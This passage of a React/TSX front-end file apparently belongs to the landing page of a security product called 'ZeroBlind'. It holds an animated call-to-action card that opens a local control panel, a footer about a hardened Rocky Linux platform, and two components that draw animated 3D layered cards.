          <motion.div
            id="launch-console"
            initial={{ opacity: 0, y: 28 }}
            whileInView={{ opacity: 1, y: 0 }}
            viewport={{ once: true }}
            transition={{ duration: 0.65 }}
            onMouseMove={(e) => {
              const r = e.currentTarget.getBoundingClientRect()
              ctaX.set(e.clientX - r.left)
              ctaY.set(e.clientY - r.top)
            }}
            className="zb-titanium-card group relative mt-20 overflow-hidden rounded-3xl p-8 text-center sm:p-14"
          >
            <motion.div
              aria-hidden="true"
              className="pointer-events-none absolute -inset-px opacity-0 transition-opacity duration-300 group-hover:opacity-100"
              style={{ background: ctaGlow }}
            />

            <div className="relative z-10 mx-auto max-w-2xl">
              <div className="mb-4 flex justify-center">
                <motion.img
                  src="/logo.png"
                  alt="ZeroBlind"
                  animate={{ scale: [1, 1.05, 1] }}
                  transition={{ duration: 3.6, repeat: Infinity, ease: 'easeInOut' }}
                  className="h-16 w-16 rounded-full object-contain drop-shadow-[0_0_24px_rgba(245,130,32,0.5)]"
                />
              </div>

              <div className="inline-flex items-center gap-2 rounded-full border border-[#EAE3D5]/15 bg-white/[0.04] px-3.5 py-1 text-xs font-medium text-[#EAE3D5]/80">
                <Terminal className="h-3.5 w-3.5 text-[#E5A97C]" />
                <span>Live Operational Handoff &middot; 127.0.0.1:9443</span>
              </div>

              <h2 className="font-display mt-5 text-balance text-3xl font-semibold tracking-[-0.03em] text-[#F7F4EE] sm:text-5xl">
                Architecture proven.{' '}
                <span className="text-[#EAE3D5]/60">Step inside the live console.</span>
              </h2>

              <p className="mt-4 text-sm leading-relaxed text-[#EAE3D5]/70 sm:text-base">
                Transition directly into the operational ZeroBlind Control Panel to query{' '}
                <strong className="text-[#F7F4EE]">ZeroBlind Sentinel AI</strong>, inspect live node custody, filter
                OpenSCAP controls, and monitor the mutual-TLS audit stream.
              </p>

              <div className="mt-8 flex justify-center">
                <motion.button
                  type="button"
                  onClick={onEnterConsole}
                  whileHover={{ scale: 1.04, y: -2 }}
                  whileTap={{ scale: 0.97 }}
                  className="inline-flex cursor-pointer items-center gap-3 rounded-full bg-[#F7F4EE] px-8 py-4 text-sm font-semibold text-[#07080A] shadow-[0_18px_48px_-10px_rgba(247,244,238,0.45)] transition-colors hover:bg-white sm:text-base"
                >
                  <img src="/logo.png" alt="" aria-hidden="true" className="h-5 w-5 rounded-full object-contain" />
                  <span>Enter ZeroBlind Control Panel</span>
                  <ArrowRight className="h-4 w-4" />
                </motion.button>
              </div>
            </div>
          </motion.div>
        </div>
      </section>

      <footer className="border-t border-[#EAE3D5]/10 py-10 text-center text-xs text-[#EAE3D5]/45">
        <div className="mx-auto flex max-w-6xl flex-wrap items-center justify-center gap-2.5 px-6">
          <img src="/logo.png" alt="ZeroBlind" className="h-5 w-5 rounded-full object-contain" />
          <span>
            ZeroBlind &middot; Hardened Rocky Linux 9.9 Platform &amp; Cryptographic Flight Recorder &middot; Measured via
            OpenSCAP (<code className="font-mono-tech">ssg-rl9-ds.xml</code>); formal CIS/ISO/FIPS certification is not
            claimed.
          </span>
        </div>
      </footer>
    </div>
  )
}

function HeroStratumPlate({
  index,
  spread,
  title,
  subtitle,
  accent,
  isVault
}: {
  index: number
  spread: ReturnType<typeof useTransform<number, number>>
  title: string
  subtitle: string
  accent: string
  isVault: boolean
}): React.JSX.Element {
  const z = useTransform(spread, (s) => (index - 1.5) * s)
  return (
    <motion.div
      style={{ translateZ: z }}
      className={` absolute inset-8 flex flex-col justify-between rounded-2xl border p-4 backdrop-blur-md ${
        isVault
          ? 'border-[#2FB87E]/60 bg-[#0B1F17]/90 shadow-[0_0_40px_rgba(47,184,126,0.25)]'
          : 'border-[#EAE3D5]/20 bg-[#14171F]/82 shadow-[0_16px_32px_rgba(0,0,0,0.65)]'
      }`}
    >
      <div className="flex items-center justify-between">
        {isVault ? (
          <img src="/logo.png" alt="ZeroBlind Vault" className="h-4 w-4 rounded-full object-contain" />
        ) : (
          <span className="h-2 w-2 rounded-full" style={{ backgroundColor: accent }} />
        )}
        <span className="font-mono-tech text-[10px] tracking-wider text-[#EAE3D5]/60 uppercase">{subtitle}</span>
      </div>
      <div className="flex items-center justify-between border-t border-white/10 pt-2.5">
        <span className="font-mono-tech text-xs font-semibold text-[#F7F4EE]" translate="no">
          {title}
        </span>
        <Lock className="h-3.5 w-3.5" style={{ color: accent }} />
      </div>
    </motion.div>
  )
}

function ScrollExplodedPlate({
  slot,
  gap,
  isFocused,
  accent,
  node,
  label
}: {
  slot: number
  gap: ReturnType<typeof useTransform<number, number>>
  isFocused: boolean
  accent: string
  node: string
  label: string
}): React.JSX.Element {
  const z = useTransform(gap, (g) => (slot - 1.5) * g)
  return (
    <motion.div
      style={{ translateZ: z }}
      animate={{
        scale: isFocused ? 1.06 : 0.95,
        borderColor: isFocused ? accent : 'rgba(234, 227, 213, 0.14)'
      }}
      transition={{ duration: 0.35 }}
      className="absolute inset-8 flex flex-col justify-between rounded-3xl border-2 bg-[#12151C]/90 p-6 shadow-[0_24px_48px_rgba(0,0,0,0.75)] backdrop-blur-xl"
    >
      <div className="flex items-center justify-between">
        <span
          className="rounded-full px-2.5 py-0.5 font-mono-tech text-[10px] font-semibold uppercase"
          style={{
            backgroundColor: isFocused ? `${accent}24` : 'rgba(255,255,255,0.05)',
            color: isFocused ? accent : 'rgba(234,227,213,0.55)'
          }}
        >
          {label}
        </span>
        <span
          className="h-2.5 w-2.5 rounded-full"
          style={{
            backgroundColor: isFocused ? accent : 'rgba(234,227,213,0.25)',
            boxShadow: isFocused ? `0 0 14px ${accent}` : 'none'
          }}
        />
      </div>

      <div className="my-auto grid grid-cols-3 gap-2 opacity-60">
        <div className="h-1.5 rounded-full bg-white/15" />
        <div className="h-1.5 rounded-full" style={{ backgroundColor: isFocused ? accent : 'rgba(255,255,255,0.12)' }} />
        <div className="h-1.5 rounded-full bg-white/15" />
      </div>

      <div className="flex items-center justify-between border-t border-white/10 pt-3">
        <span className="font-mono-tech text-sm font-semibold text-[#F7F4EE]" translate="no">
          {node}
        </span>
        <span className="font-mono-tech text-[10px] text-[#EAE3D5]/55">
          {isFocused ? 'ACTIVE PLANE' : 'ISOLATED'}
        </span>
      </div>
    </motion.div>
  )
}
